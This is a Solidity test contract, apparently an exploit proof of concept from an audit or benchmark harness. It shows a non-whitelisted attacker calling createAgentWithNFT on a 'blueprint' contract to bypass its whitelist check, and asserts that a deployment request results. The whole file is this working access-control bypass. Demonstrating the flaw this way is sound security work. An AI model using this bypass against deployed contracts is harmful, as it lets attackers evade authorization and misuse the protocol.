// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L11_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker;
    address private constant DUMMY_USER = address(0xBEEF);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        attacker = vm.addr(0xB0B);
        _attacker(attacker);
        _protocol(address(blueprint));
        nft.mint(attacker, 1);
        blueprint.resetAgentCreationStatus(DUMMY_USER, 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _setup();
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker whitelisted");
        bytes32 projId = keccak256("attackerProject");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projId, "proposal", address(0), "server", 1
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
